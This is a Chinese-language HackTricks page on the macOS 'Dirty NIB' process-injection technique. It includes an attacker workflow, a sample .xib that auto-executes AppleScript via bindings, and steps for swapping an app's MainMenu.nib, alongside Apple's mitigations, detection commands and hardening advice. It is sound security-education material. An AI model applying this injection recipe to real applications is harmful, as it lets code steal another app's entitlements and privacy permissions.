# macOS Dirty NIB

{{#include ../../../banners/hacktricks-training.md}}

Dirty NIB 是指滥用已签名 macOS 应用程序包中的 Interface Builder 文件（.xib/.nib），在目标进程中执行攻击者控制的逻辑，从而继承其权利和 TCC 权限。这项技术最初由 xpn（MDSec）记录，之后由 Sector7 加以推广并大幅扩展， 他们还介绍了 Apple 在 macOS 13 Ventura 和 macOS 14 Sonoma 中采取的缓解措施。<sup>[[1]](#references)[[2]](#references)</sup> 背景信息和深入分析请参阅文末的参考资料。

> 简而言之
> • macOS 13 Ventura 之前：替换应用程序包中的 MainMenu.nib（或其他启动时加载的 nib），就能可靠地实现进程注入，而且往往还能提升权限。  
> • 从 macOS 13（Ventura）开始，并在 macOS 14（Sonoma）中进一步加强：首次启动时的深度验证、应用程序包保护、启动约束，以及新增加的 TCC“应用程序管理”权限，基本上可以阻止其他无关应用程序在启动后篡改 nib。在少数特定情况下，攻击仍可能奏效（例如，同一开发者的工具修改其自有应用程序，或用户授予终端“应用程序管理”/“完全磁盘访问”权限）。

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>什么是 NIB/XIB 文件

Nib（NeXT Interface Builder 的简称）文件是 AppKit 应用程序使用的序列化 UI 对象图。现代版 Xcode 会将可编辑的 XML .xib 文件编译为 .nib 文件。典型的应用程序通过 `NSApplicationMain()` 加载主界面；该函数会读取应用程序 Info.plist 中的 `NSMainNibFile` 键，并在运行时实例化对象图。

使攻击得以实现的要点：
- NIB 加载会实例化任意 Objective-C 类，而无需这些类遵循 NSSecureCoding 协议（如果没有 `initWithCoder:`，Apple 的 nib 加载器会回退到 `init`/`initWithFrame:`）。
- 可以滥用 Cocoa Bindings，在实例化 nib 时调用方法，包括无需用户交互的链式调用。


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>Dirty NIB 注入流程（攻击者视角）

Ventura 之前的经典流程：
1) 创建恶意 .xib 文件
- 添加一个 `NSAppleScript` 对象（或其他“工具”类，例如 `NSTask`）。
- 添加一个 `NSTextField`，其标题中包含载荷（例如 AppleScript 或命令参数）。
- 添加一个或多个 `NSMenuItem` 对象，并通过绑定将其连接到目标对象的方法。

2) 无需用户点击即可自动触发
- 使用绑定设置菜单项的目标和选择器，然后调用私有方法 `_corePerformAction`，使操作在 nib 加载时自动触发。这样就不需要用户点击按钮。

以下是 .xib 中自动触发链的简化示例（为清晰起见，略有删节）：
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
这样一来，nib 加载时就能在目标进程中执行任意 AppleScript。<sup>[[1]](#references)</sup> 更高级的调用链还可以：
- 实例化任意 AppKit 类（例如 `NSTask`），并调用类似 `-launch` 的无参数方法。
- 通过上述绑定技巧，使用对象参数调用任意选择器。
- 加载 AppleScriptObjC.framework，以桥接到 Objective‑C，甚至调用选定的 C API。
- 在仍包含 Python.framework 的旧版系统上，桥接到 Python，然后使用 `ctypes` 调用任意 C 函数（Sector7 的研究）。<sup>[[2]](#references)</sup>

3) 替换应用的 nib 文件
- 将 target.app 复制到可写位置，用恶意 nib 替换例如 `Contents/Resources/MainMenu.nib` 的文件，然后运行 target.app。在 Ventura 之前，首次通过 Gatekeeper 评估后，后续启动只会进行浅层签名检查，因此不会重新验证非可执行资源（例如 .nib）。

用于可见测试的 AppleScript 示例负载：
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>现代 macOS 防护措施（Ventura/Monterey/Sonoma/Sequoia）

Apple 引入了多项系统级缓解措施，大幅降低了 Dirty NIB 在现代 macOS 上的可行性：<sup>[[2]](#references)</sup>
- 首次启动时深度验证及应用包保护（macOS 13 Ventura）
  - 任何应用首次运行时（无论是否带有隔离属性），都会对应用包中的所有资源进行深度签名检查。此后，应用包会受到保护：只有来自同一开发者的应用（或获得该应用明确许可的应用）才能修改其内容。其他应用需要新的 TCC“应用管理”权限，才能写入另一个应用的应用包。
- 启动约束（macOS 13 Ventura）
  - 系统或 Apple 随附的应用无法复制到其他位置后再启动；这使得“复制到 /tmp、打补丁、运行”的方法无法用于操作系统应用。
- macOS 14 Sonoma 的改进
  - Apple 加强了应用管理，并修复了 Sector7 指出的已知绕过漏洞（例如 CVE‑2023‑40450）。Python.framework 更早已被移除（macOS 12.3），因此一些权限提升攻击链也无法继续使用。
- Gatekeeper／隔离属性方面的变化
  - 如需进一步了解 Gatekeeper、来源证明以及影响此技术的评估机制变化，请参阅下方引用的页面。

> 实际影响
> • 在 Ventura 及更高版本中，通常无法修改第三方应用的 .nib，除非你的进程拥有“应用管理”权限，或由与目标应用相同的 Team ID 签名（例如开发者工具）。  
> • 向 shell／终端授予“应用管理”或“完全磁盘访问”权限，实际上会重新开放这一攻击面，使任何能在该终端上下文中执行代码的程序都能利用它。


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>应对启动约束

从 Ventura 开始，启动约束会阻止许多 Apple 应用从非默认位置运行。如果你依赖 Ventura 之前的工作流程（例如将 Apple 应用复制到临时目录、修改 `MainMenu.nib`，再启动应用），那么在 >= 13.0 上预计会失败。


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>枚举目标和 nib 文件（适用于研究／旧版系统）

- 定位 UI 由 nib 驱动的应用：
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- 在软件包中查找候选 nib 资源：
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- 深度验证代码签名（如果你篡改了资源却未重新签名，验证会失败）：
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> 注意：在现代 macOS 上，未经适当授权而尝试写入其他应用的软件包时，也会受到软件包保护/TCC 的阻止。


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>检测与 DFIR 提示

- 监控软件包资源的文件完整性
  - 监视已安装应用中 `Contents/Resources/*.nib` 和其他非可执行资源的 mtime/ctime 变化。
- 统一日志与进程行为
  - 监控 GUI 应用中意外执行的 AppleScript，以及加载 AppleScriptObjC 或 Python.framework 的进程。例如：
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- 主动评估
  - 定期对关键应用运行 `codesign --verify --deep`，确保资源保持完整。
- 权限上下文
  - 审计哪些用户/进程拥有 TCC“App Management”或“完全磁盘访问”权限（尤其是终端和管理代理）。从通用 shell 中移除这些权限，可避免轻易重新启用 Dirty NIB 式篡改。


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>防御性加固（开发者与防御人员）

- 优先使用编程方式构建 UI，或限制从 nib 实例化的内容。避免在 nib 图中包含功能强大的类（例如 `NSTask`），并避免使用会间接调用任意对象选择器的绑定。
- 采用启用了库验证的强化运行时（现代应用的标准配置）。虽然这本身无法阻止 nib 注入，但可以阻止轻易加载原生代码，迫使攻击者只能使用脚本载荷。
- 不要在通用工具中申请或依赖广泛的 App Management 权限。如果 MDM 要求使用 App Management，请将其上下文与用户驱动的 shell 隔离。
- 定期验证应用软件包的完整性，并使更新机制能够自动修复软件包资源。


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>HackTricks 相关文章

进一步了解会影响此技术的 Gatekeeper、隔离属性和来源信息变更：

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [xpn – DirtyNIB（原始文章，附 Pages 示例）](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – 将进程注入带入视图：利用 nib 文件攻击所有 macOS 应用（2024 年 4 月 5 日）](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
